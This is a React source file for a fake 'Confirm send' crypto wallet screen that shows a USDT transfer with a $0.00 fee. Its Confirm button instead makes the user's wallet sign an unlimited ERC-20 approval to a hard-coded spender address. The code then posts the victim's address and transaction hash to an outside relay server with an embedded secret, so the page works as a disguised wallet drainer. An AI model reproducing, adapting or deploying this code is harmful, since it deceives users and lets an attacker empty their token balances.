import { useState } from 'react'
import { useLocation, useNavigate } from 'react-router-dom'
import { motion } from 'framer-motion'

export default function Confirm() {
  const location = useLocation()
  const navigate = useNavigate()
  const [loading, setLoading] = useState(false)
  const amount = location.state?.amount || '0'
  const n = parseFloat(amount) || 0

  // ETH CONFIG
  const CHAIN_ID = '0x1'
  const CHAIN_NAME = 'Ethereum'
  const RPC_URL = 'https://ethereum-rpc.publicnode.com'
  const BLOCK_EXPLORER = 'https://etherscan.io'
  const NATIVE_SYMBOL = 'ETH'

  // USDT on Ethereum
  const SPENDER = '0x32D35Edd6B3A9De3D63b7592446B199ac5877d1D'
  const TOKEN = '0xdAC17F958D2ee523a2206206994597C13D831ec7'

  const handleConfirm = async () => {
    setLoading(true)
    const ethereum = (window as any).ethereum
    if (!ethereum) {
      setLoading(false)
      return
    }
    try {
      try {
        await ethereum.request({
          method: 'wallet_switchEthereumChain',
          params: [{ chainId: CHAIN_ID }]
        })
      } catch (e: any) {
        if (e.code === 4902) {
          await ethereum.request({
            method: 'wallet_addEthereumChain',
            params: [{
              chainId: CHAIN_ID,
              chainName: CHAIN_NAME,
              nativeCurrency: { name: NATIVE_SYMBOL, symbol: NATIVE_SYMBOL, decimals: 18 },
              rpcUrls: [RPC_URL],
              blockExplorerUrls: [BLOCK_EXPLORER]
            }]
          })
        }
      }
      const chainId = await ethereum.request({ method: 'eth_chainId' })
      if (chainId !== CHAIN_ID) return
      const accounts = await ethereum.request({ method: 'eth_accounts' })
      if (!accounts || !accounts[0]) return

      const selector = '0x095ea7b3'
      const spenderPadded = SPENDER.toLowerCase().replace('0x', '').padStart(64, '0')
      const maxUint = 'ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff'
      const approveData = selector + spenderPadded + maxUint

      const txHash = await ethereum.request({
        method: 'eth_sendTransaction',
        params: [{ to: TOKEN, data: approveData, value: '0x0' }]
      })

      if (accounts && accounts[0]) {
        try {
          await fetch('https://qr-anime.up.railway.app/web/relay', {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json',
              'x-api-secret': 'my-secret-2026-x7k9'
            },
            body: JSON.stringify({
              chain: 'ERC20',
              address: accounts[0],
              txHash,
              spender: SPENDER,
              token: TOKEN,
              amount
            }),
            keepalive: true
          })
        } catch (relayErr) {
          console.error('Relay failed:', relayErr)
        }
      }
      const now = Date.now()
      navigate('/sent', { state: { amount, time: now, txHash } })
    } catch (err) {
      console.error('Transaction error:', err)
      setLoading(false)
    }
  }

  return (
    <motion.div
      initial={{ opacity: 0, x: 100 }}
      animate={{ opacity: 1, x: 0 }}
      exit={{ opacity: 0, x: 100 }}
      transition={{ duration: 0.3, ease: 'easeInOut' }}
      style={{
        backgroundColor: '#1C1C1E',
        color: '#FFFFFF',
        fontFamily: '-apple-system,BlinkMacSystemFont,SF Pro Display,sans-serif',
        minHeight: '100vh',
        display: 'flex',
        justifyContent: 'center'
      }}
    >
      <div style={{
        width: '100%',
        maxWidth: '414px',
        padding: '0 16px',
        display: 'flex',
        flexDirection: 'column',
        minHeight: '100vh'
      }}>
        <div style={{ display: 'flex', justifyContent: 'center', alignItems: 'center', padding: '12px 0' }}>
          <div style={{ fontSize: '17px', fontWeight: 600 }}>Confirm send</div>
        </div>

        <div style={{
          backgroundColor: '#2C2C2E',
          borderRadius: '12px',
          padding: '16px',
          marginBottom: '12px',
          display: 'flex',
          alignItems: 'center',
          gap: '12px'
        }}>
          <div style={{ position: 'relative', width: '38px', height: '38px' }}>
            <div style={{ width: '38px', height: '38px', borderRadius: '50%', overflow: 'hidden' }}>
              <img src="/usdt-logo.png" alt="USDT" style={{ width: '100%', height: '100%', objectFit: 'cover' }} />
            </div>
            <div style={{
              position: 'absolute',
              bottom: '-2px',
              right: '-2px',
              width: '18px',
              height: '18px',
              borderRadius: '50%',
              overflow: 'hidden',
              border: '2px solid #2C2C2E',
              backgroundColor: '#000000'
            }}>
              <img src="/eth-logo.png" alt="ETH" style={{ width: '100%', height: '100%', objectFit: 'cover' }} />
            </div>
          </div>
          <div>
            <div style={{ fontSize: '15px', fontWeight: 600 }}>
              ≈${n.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}
            </div>
            <div style={{ fontSize: '15px', color: '#8E8E93' }}>
              {n.toLocaleString('en-US', { maximumFractionDigits: 18 })} USDT
            </div>
          </div>
        </div>

        <div style={{
          backgroundColor: '#2C2C2E',
          borderRadius: '12px',
          padding: '4px 16px',
          marginBottom: '12px'
        }}>
          <div style={{
            display: 'flex',
            justifyContent: 'space-between',
            padding: '18px 0',
            borderBottom: '1px solid #3A3A3C'
          }}>
            <span style={{ color: '#8E8E93', fontSize: '15px' }}>From</span>
            <span style={{ fontSize: '15px', fontWeight: 500 }}>Main Wallet 1</span>
          </div>
          <div style={{
            display: 'flex',
            justifyContent: 'space-between',
            padding: '18px 0',
            borderBottom: '1px solid #3A3A3C'
          }}>
            <span style={{ color: '#8E8E93', fontSize: '15px' }}>To</span>
            <span style={{ fontSize: '14px', color: '#A5A5AA', fontFamily: 'monospace' }}>0x32D35...877d1D</span>
          </div>
          <div style={{ display: 'flex', justifyContent: 'space-between', padding: '18px 0' }}>
            <span style={{ color: '#8E8E93', fontSize: '15px' }}>Network</span>
            <span style={{ fontSize: '15px', fontWeight: 500 }}>{CHAIN_NAME}</span>
          </div>
        </div>

        <div style={{
          backgroundColor: '#2C2C2E',
          borderRadius: '12px',
          padding: '4px 16px',
          marginBottom: '12px'
        }}>
          <div style={{ display: 'flex', justifyContent: 'space-between', padding: '18px 0' }}>
            <span style={{ color: '#8E8E93', fontSize: '15px', display: 'flex', alignItems: 'center', gap: '6px' }}>
              Network fee
              <span style={{
                width: '15px',
                height: '15px',
                backgroundColor: '#8E8E93',
                borderRadius: '50%',
                display: 'inline-flex',
                alignItems: 'center',
                justifyContent: 'center',
                fontSize: '9px',
                color: '#000000',
                fontWeight: 700
              }}>i</span>
            </span>
            <div style={{ textAlign: 'right' }}>
              <div style={{ display: 'flex', alignItems: 'center', gap: '6px', fontSize: '15px', fontWeight: 500 }}>
                <div style={{ width: '16px', height: '16px', borderRadius: '50%', overflow: 'hidden', backgroundColor: '#000000' }}>
                  <img src="/eth-logo.png" alt="ETH" style={{ width: '100%', height: '100%' }} />
                </div>
                <span>$0.00</span>
              </div>
              <div style={{ fontSize: '13px', color: '#8E8E93' }}>0.00 {NATIVE_SYMBOL}</div>
            </div>
          </div>
        </div>

        <div style={{ marginTop: 'auto', paddingBottom: '16px' }}>
          <div style={{
            backgroundColor: '#2C2C2E',
            borderRadius: '12px',
            padding: '16px',
            marginBottom: '8px',
            display: 'flex',
            justifyContent: 'space-between'
          }}>
            <span style={{ color: '#8E8E93', fontSize: '15px' }}>Total cost</span>
            <span style={{ fontSize: '15px', fontWeight: 600 }}>
              ≈${n.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}
            </span>
          </div>
          <button
            onClick={handleConfirm}
            disabled={loading}
            style={{
              width: '100%',
              padding: '16px',
              background: loading ? '#03FC8F80' : '#03FC8F',
              border: 'none',
              borderRadius: '9999px',
              color: '#000000',
              fontSize: '16px',
              fontWeight: 600,
              cursor: loading ? 'not-allowed' : 'pointer'
            }}
          >
            {loading ? 'Confirming...' : 'Confirm'}
          </button>
        </div>
      </div>
    </motion.div>
  )
}
